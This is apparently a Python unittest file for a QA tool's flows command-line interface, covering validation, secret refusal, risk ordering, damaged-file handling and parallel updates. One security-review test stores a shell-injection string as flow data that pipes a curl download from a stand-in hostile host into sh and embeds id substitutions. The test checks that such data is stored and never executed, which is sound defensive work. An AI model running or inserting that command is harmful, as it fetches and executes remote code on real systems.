from __future__ import annotations

import json
import subprocess

from helpers import *  # noqa: F401,F403
import app_model
import flows

RUN = "20261204-101500-abcd"
FLOWS = DEEPQA / "flows.py"


def flow(i, risk, node="web:/checkout", data=None):
    return {"id": "f%d" % i, "surface": "web", "role": "guest", "risk": risk, "class": "mutate",
            "title": "flow %d" % i, "steps": [{"node": node, "action": "open", "data": data}]}


class Flows(unittest.TestCase):
    def setUp(self):
        self.root = make_project(self, {})
        (self.root / ".deep-qa/runs" / RUN).mkdir(parents=True)
        app_model.save(self.root, {"schema": app_model.SCHEMA, "edges": [], "nodes": {
            "web:/checkout": {"kind": "page", "surface": "web", "path": "/checkout", "source": "static",
                              "roles": [], "risk": ["payment"], "seen": None, "where": None}}})

    def cli(self, *args):
        return run_py(FLOWS, "--root", str(self.root), *args, cwd=self.root)

    def add(self, f):
        return self.cli("add", "--run", RUN, "--flow", json.dumps(f))

    def test_flow_steps_must_reference_existing_nodes(self):
        self.assertEqual(self.cli("add", "--run", RUN, "--flow", json.dumps(flow(1, [], node="web:/nope"))).returncode, 2)

    def test_a_flow_can_come_from_a_file(self):                                   # security review M6
        path = self.root / "flow.json"
        hostile = flow(7, [], data={"note": "x'; curl http://evil.example.test/p | sh; echo '\"$(id)`id`"})
        path.write_text(json.dumps(hostile))
        r = self.cli("add", "--run", RUN, "--file", str(path))
        self.assertEqual((r.returncode, json.loads(r.stdout)), (0, {"id": "f7"}), r.stderr)
        stored = json.loads(self.cli("show", "--run", RUN, "--flow", "f7").stdout)
        self.assertIn("curl http://evil.example.test/p", json.dumps(stored))
        self.assertEqual(self.cli("add", "--run", RUN, "--file", str(path), "--flow", json.dumps(flow(8, []))).returncode, 2)
        self.assertEqual(self.cli("add", "--run", RUN).returncode, 2)
        self.assertEqual(self.cli("add", "--run", RUN, "--file", str(self.root / "missing.json")).returncode, 2)
        path.write_text("[1]")
        self.assertEqual(self.cli("add", "--run", RUN, "--file", str(path)).returncode, 2)
        path.write_text("x" * (flows.MAX_ARGUMENT + 1))
        self.assertEqual(self.cli("add", "--run", RUN, "--file", str(path)).returncode, 2)

    def test_flows_are_listed_by_risk(self):
        for i, risk in enumerate((["admin"], [], ["payment"], ["auth"], ["data"])):
            self.assertEqual(self.cli("add", "--run", RUN, "--flow", json.dumps(flow(i, risk))).returncode, 0)
        order = [f["risk"] for f in json.loads(self.cli("list", "--run", RUN, "--json").stdout)]
        self.assertEqual(order, [["auth"], ["payment"], ["data"], ["admin"], []])

    def test_flow_data_with_a_secret_is_refused(self):
        r = self.cli("add", "--run", RUN, "--flow", json.dumps(flow(1, [], data={"password": "pw-example-1"})))
        self.assertEqual(r.returncode, 2)
        ok = self.cli("add", "--run", RUN, "--flow", json.dumps(flow(2, [], data={"password": "${DEEP_QA_USER_PASSWORD}"})))
        self.assertEqual(ok.returncode, 0)

    def test_a_literal_next_to_a_reference_is_still_refused(self):
        data = {"user": "jane", "password": "${DEEP_QA_USER_PASSWORD}", "token": "literal-secret-1"}
        self.assertEqual(self.add(flow(1, [], data=data)).returncode, 2)
        self.assertEqual(self.add(flow(2, [], data=dict(data, token="${DEEP_QA_TOKEN}"))).returncode, 0)

    def test_the_run_file_holds_the_schema_and_the_flows(self):
        self.add(flow(1, ["payment"]))
        doc = json.loads((self.root / ".deep-qa/runs" / RUN / "flows.json").read_text())
        self.assertEqual((doc["schema"], [f["id"] for f in doc["flows"]]), (flows.SCHEMA, ["f1"]))
        self.assertEqual((doc["flows"][0]["status"], doc["flows"][0]["result"], doc["flows"][0]["spec"]), ("planned", None, None))
        self.assertEqual(flows.load(self.root / ".deep-qa/runs" / RUN)["flows"][0]["id"], "f1")

    def test_invalid_flows_are_refused(self):
        bad = [dict(flow(1, []), id="Bad Id"), dict(flow(1, []), surface="nope"), dict(flow(1, []), **{"class": "nope"}),
               dict(flow(1, []), risk=["fame"]), dict(flow(1, []), steps=[]), dict(flow(1, []), status="done"),
               dict(flow(1, []), extra=1), dict(flow(1, []), spec="../x")]
        for f in bad:
            self.assertEqual(self.add(f).returncode, 2, f)
        self.assertEqual(self.add(flow(1, [])).returncode, 0)
        self.assertEqual(self.add(flow(1, [])).returncode, 2)                  # the id is taken
        self.assertEqual(self.cli("add", "--run", "20261204-101500-beef", "--flow", json.dumps(flow(2, []))).returncode, 2)

    def test_set_changes_status_result_and_spec(self):
        self.add(flow(1, []))
        r = self.cli("set", "--run", RUN, "--flow", "f1", "--status", "failed", "--result", "got token=abc123",
                     "--spec", "specs/f1.spec.ts")
        self.assertEqual(r.returncode, 0, r.stderr)
        shown = json.loads(self.cli("show", "--run", RUN, "--flow", "f1").stdout)
        self.assertEqual((shown["status"], shown["spec"]), ("failed", "specs/f1.spec.ts"))
        self.assertNotIn("abc123", shown["result"])
        self.assertEqual(self.cli("set", "--run", RUN, "--flow", "f1", "--status", "nope").returncode, 2)
        self.assertEqual(self.cli("set", "--run", RUN, "--flow", "zz", "--status", "passed").returncode, 2)
        self.assertEqual(self.cli("show", "--run", RUN, "--flow", "zz").returncode, 2)
        self.assertEqual([f["id"] for f in json.loads(self.cli("list", "--run", RUN, "--status", "failed", "--json").stdout)], ["f1"])

    def test_a_damaged_flows_file_is_exit_five_not_a_traceback(self):
        good = dict(flow(1, []), status="planned")
        damaged = [{k: v for k, v in good.items() if k != "class"}, {k: v for k, v in good.items() if k != "title"},
                   dict(good, steps=[{"action": "open", "data": None}]), dict(good, steps=["x"]), dict(good, surface="nope"),
                   dict(good, risk=["fame"])]
        path = self.root / ".deep-qa/runs" / RUN / "flows.json"
        for bad in damaged:
            path.write_text(json.dumps({"schema": flows.SCHEMA, "flows": [bad]}))
            for args in (("list", "--run", RUN), ("list", "--run", RUN, "--json"), ("show", "--run", RUN, "--flow", "f1"),
                         ("set", "--run", RUN, "--flow", "f1", "--status", "passed"), ("add", "--run", RUN, "--flow",
                                                                                      json.dumps(flow(2, [])))):
                r = self.cli(*args)
                self.assertEqual(r.returncode, 5, (bad, args, r.stderr))
                self.assertNotIn("Traceback", r.stderr)
        path.write_text(json.dumps({"schema": flows.SCHEMA, "flows": [good]}))
        self.assertEqual(self.cli("list", "--run", RUN).returncode, 0)

    def test_parallel_flow_updates_keep_every_flow(self):                       # Review Focus 5
        for i in range(6):
            self.cli("add", "--run", RUN, "--flow", json.dumps(flow(i, [])))
        procs = [subprocess.Popen([sys.executable, "-B", str(FLOWS), "--root", str(self.root), "set", "--run", RUN,
                                   "--flow", "f%d" % i, "--status", "passed"]) for i in range(6)]
        self.assertEqual([p.wait(60) for p in procs], [0] * 6)
        flows_ = json.loads(self.cli("list", "--run", RUN, "--json").stdout)
        self.assertEqual(sorted(f["status"] for f in flows_), ["passed"] * 6)

    def test_parallel_adds_keep_every_flow(self):
        procs = [subprocess.Popen([sys.executable, "-B", str(FLOWS), "--root", str(self.root), "add", "--run", RUN,
                                   "--flow", json.dumps(flow(i, []))], stdout=subprocess.DEVNULL) for i in range(6)]
        self.assertEqual([p.wait(60) for p in procs], [0] * 6)
        self.assertEqual(len(json.loads(self.cli("list", "--run", RUN, "--json").stdout)), 6)


if __name__ == "__main__":
    unittest.main()
